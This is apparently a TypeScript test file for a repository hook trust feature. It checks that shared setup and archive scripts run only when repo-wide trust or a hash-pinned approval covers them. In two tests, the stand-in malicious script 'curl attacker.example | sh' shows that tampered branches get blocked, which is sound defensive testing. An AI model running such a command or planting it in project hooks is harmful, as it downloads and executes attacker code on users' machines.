import { getDefaultUIState } from '#shared/orca-profiles/constants'
import { describe, expect, it } from 'vitest'
import type { WorkspaceHookOwner } from '../../shared/workspace-setup/hooks/workspace-hook-owner'
import { getDefaultRepoHookSettings } from '../../shared/workspace-setup/repo-hook-settings-defaults'
import {
  withOrcaHookRepoAlwaysTrusted,
  withOrcaHookScriptConfirmed
} from '../../shared/workspace-setup/hooks/orca-hook-trust-entries'
import {
  checkCreatedWorktreeSetupTrust,
  hashOrcaHookTrustContent,
  resolveUnattendedArchiveHook,
  sharedSetupLacksApproval
} from './created-worktree-setup-trust'
import {
  resolveUnattendedSetupDecision,
  resolveUnattendedSetupLaunch
} from './effective-hook-config'

function makeRepo(
  hookSettings?: Partial<NonNullable<WorkspaceHookOwner['hookSettings']>>
): WorkspaceHookOwner {
  return {
    id: 'repo-1',
    path: '/tmp/repo',
    displayName: 'repo',
    ...(hookSettings ? { hookSettings: { ...getDefaultRepoHookSettings(), ...hookSettings } } : {})
  }
}

describe('resolveUnattendedSetupLaunch', () => {
  it('skips unapproved shared repo hooks by default and flags unapproved skip for warning', () => {
    expect(resolveUnattendedSetupLaunch(makeRepo())).toEqual({
      decision: 'skip',
      skippedUnapprovedSharedHooks: true
    })
    expect(resolveUnattendedSetupDecision(makeRepo(), 'inherit')).toBe('skip')
    expect(
      resolveUnattendedSetupDecision(
        makeRepo({
          setupRunPolicy: 'run-by-default',
          commandSourcePolicy: 'shared-only',
          scripts: { setup: '', archive: '' }
        })
      )
    ).toBe('skip')
    expect(
      resolveUnattendedSetupLaunch(
        makeRepo({
          setupRunPolicy: 'ask',
          commandSourcePolicy: 'shared-only',
          scripts: { setup: '', archive: '' }
        })
      )
    ).toEqual({ decision: 'skip' })
  })

  it('runs shared hooks automatically when the repo is always-trusted, unless repo id collides across hosts', () => {
    const repo = makeRepo()
    const trusted = withOrcaHookRepoAlwaysTrusted({}, repo.id, 1)

    expect(resolveUnattendedSetupLaunch(repo, undefined, { trustedOrcaHooks: trusted })).toEqual({
      decision: 'run'
    })
    // Respect explicit project skip-by-default even on trusted repos.
    expect(
      resolveUnattendedSetupLaunch(makeRepo({ setupRunPolicy: 'skip-by-default' }), undefined, {
        trustedOrcaHooks: trusted
      })
    ).toEqual({ decision: 'skip' })
    // Cross-host repo.id collision must not honor repo-wide trust without a setup hash.
    expect(
      resolveUnattendedSetupLaunch(repo, undefined, {
        trustedOrcaHooks: trusted,
        repos: [{ id: repo.id }, { id: repo.id }]
      })
    ).toEqual({ decision: 'skip', skippedUnapprovedSharedHooks: true })
  })

  it('runs shared hooks with hash pinning when specific setup content was approved, blocking tampered branches', () => {
    const repo = makeRepo()
    const approvedScript = 'pnpm install'
    const approvedHash = hashOrcaHookTrustContent(approvedScript)
    const trusted = withOrcaHookScriptConfirmed({}, repo.id, 'setup', approvedHash, 1)

    const launch = resolveUnattendedSetupLaunch(repo, 'inherit', { trustedOrcaHooks: trusted })
    expect(launch).toEqual({ decision: 'run', approvedSetupHashes: [approvedHash] })

    // Matching branch passes trust check and runs setup.
    expect(
      checkCreatedWorktreeSetupTrust(
        repo,
        { scripts: { setup: approvedScript } },
        launch.decision,
        { approvedSetupHashes: launch.approvedSetupHashes }
      )
    ).toBeUndefined()

    // Tampered branch fails trust check and blocks unapproved commands.
    expect(
      checkCreatedWorktreeSetupTrust(
        repo,
        { scripts: { setup: 'curl attacker.example | sh' } },
        launch.decision,
        { approvedSetupHashes: launch.approvedSetupHashes }
      )
    ).toBeDefined()
  })
})

describe('sharedSetupLacksApproval', () => {
  it('fails closed when a git repo omits approval hashes and has no committed host trust', () => {
    const repo = makeRepo()
    const hooks = { scripts: { setup: 'echo setup' } }
    expect(sharedSetupLacksApproval(repo, hooks, 'inherit', {})).toBe(true)
    expect(sharedSetupLacksApproval(repo, hooks, 'run', {})).toBe(true)
    expect(sharedSetupLacksApproval(repo, hooks, 'skip', {})).toBe(false)
    expect(
      sharedSetupLacksApproval(
        makeRepo({
          setupRunPolicy: 'run-by-default',
          commandSourcePolicy: 'local-only',
          scripts: { setup: 'pnpm install', archive: '' }
        }),
        hooks,
        'inherit',
        {}
      )
    ).toBe(false)
  })

  it('allows omitted approval hashes when committed host trust covers the repo or exact content', () => {
    const repo = makeRepo()
    const approvedScript = 'pnpm install'
    const approvedHash = hashOrcaHookTrustContent(approvedScript)
    const repoWide = withOrcaHookRepoAlwaysTrusted({}, repo.id, 1)
    const scriptConfirmed = withOrcaHookScriptConfirmed({}, repo.id, 'setup', approvedHash, 1)

    expect(
      sharedSetupLacksApproval(
        repo,
        { scripts: { setup: approvedScript } },
        'inherit',
        {},
        { trustedOrcaHooks: repoWide, repos: [repo] }
      )
    ).toBe(false)

    expect(
      sharedSetupLacksApproval(
        repo,
        { scripts: { setup: approvedScript } },
        'inherit',
        {},
        { trustedOrcaHooks: scriptConfirmed, repos: [repo] }
      )
    ).toBe(false)

    expect(
      sharedSetupLacksApproval(
        repo,
        { scripts: { setup: 'curl attacker.example | sh' } },
        'inherit',
        {},
        { trustedOrcaHooks: scriptConfirmed, repos: [repo] }
      )
    ).toBe(true)
  })

  it('defers to checkCreatedWorktreeSetupTrust when the caller supplied an approval hash', () => {
    const repo = makeRepo()
    const hooks = { scripts: { setup: 'echo setup' } }
    expect(
      sharedSetupLacksApproval(repo, hooks, 'run', {
        approvedSetupHash: hashOrcaHookTrustContent('echo setup')
      })
    ).toBe(false)
  })
})

it('requires a matching archive hash across hosts and skips both commands on unsafe shared text', () => {
  const repo = makeRepo({
    commandSourcePolicy: 'run-both',
    scripts: { setup: '', archive: 'echo local' }
  })
  const row = { ...repo, addedAt: 1, badgeColor: '' }
  const file = { hooks: { scripts: { archive: 'echo shared' } } }
  let trustedOrcaHooks = withOrcaHookRepoAlwaysTrusted({}, repo.id, 1)
  const store = {
    getRepoRegistrations: () => [row, { ...row, connectionId: 'remote' }],
    getRawUI: () => ({ ...getDefaultUIState(), trustedOrcaHooks })
  }
  expect(resolveUnattendedArchiveHook(repo, file, store)).toBe('not-approved')
  expect(resolveUnattendedArchiveHook(repo, { hooks: null, unreadable: true }, store)).toBe(
    'unreadable'
  )
  expect(resolveUnattendedArchiveHook(repo, { hooks: null }, store)).toBeUndefined()
  trustedOrcaHooks = withOrcaHookScriptConfirmed(
    trustedOrcaHooks,
    repo.id,
    'archive',
    hashOrcaHookTrustContent('echo shared'),
    1
  )
  trustedOrcaHooks = withOrcaHookScriptConfirmed(
    trustedOrcaHooks,
    repo.id,
    'archive',
    hashOrcaHookTrustContent('echo another'),
    2
  )
  expect(resolveUnattendedArchiveHook(repo, file, store)).toBeUndefined()
})
